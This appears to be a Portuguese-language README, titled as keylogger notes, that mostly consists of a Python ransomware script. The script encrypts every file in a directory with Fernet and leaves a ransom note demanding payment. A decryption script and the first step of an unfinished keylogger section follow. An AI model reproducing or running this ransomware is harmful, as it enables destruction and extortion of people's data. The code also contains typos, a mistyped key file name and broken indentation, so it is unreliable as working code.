# keylogger

### No python digitamos:

```bash
from cryptography.fernet import Fernet 
import os 

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key,", "rb").read()

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo,"rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivo in os.walk(diretorio):
        for nome in arquivo:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def criar_mensagem_resgate():
    with open("LEIA ESSA PARADA.txt", "w") as f:
        f.write("seus arquivos foram roubados!\n")
        f.write("envia 1 kwanza se nao ja era!\n")
        f.write("depois disso eu vejo se devolvo!\n")

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("virus ta rodando pae")

if __name__=="__main__":
    main()

```

### Terminal 

python .\ransoware.py


com isso, todos os dados foram criptografados, seja senhas e dados confidensiais. a chave para desciptografar esta em chave.key


### Descriptografando

``` bash
from cryptography.fernet import Fernet 
import os 
def carregar_chave():
return oprn("chave.key", "rb").read()

def desciptografar_arquivo(arquivo, chave):
f = Fernet(chave)
with open(arquivo, "rb") as file:
dados = file.read()
dados_descriptografados = f.decrypt(dados)
with open(arquivo, "wb") as file:
file.write(dados_descriptografados)

def encontar_arquivos(diretorio):
 lista = []
    for raiz, _, arquivo in os.walk(diretorio):
        for nome in arquivo:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
  chave = carregar_chave()
  arquivos = encontrar_arquivos("test_files")
  for arquivo in arquivos:
    descriptografar_arquivo(arquivo, chave)
  print("Arquivo recuperado")

if __name__=="__main__":
    main()
   
```

## Keylogger

primeiro baixar a biblioteca pynput

pip install pynput








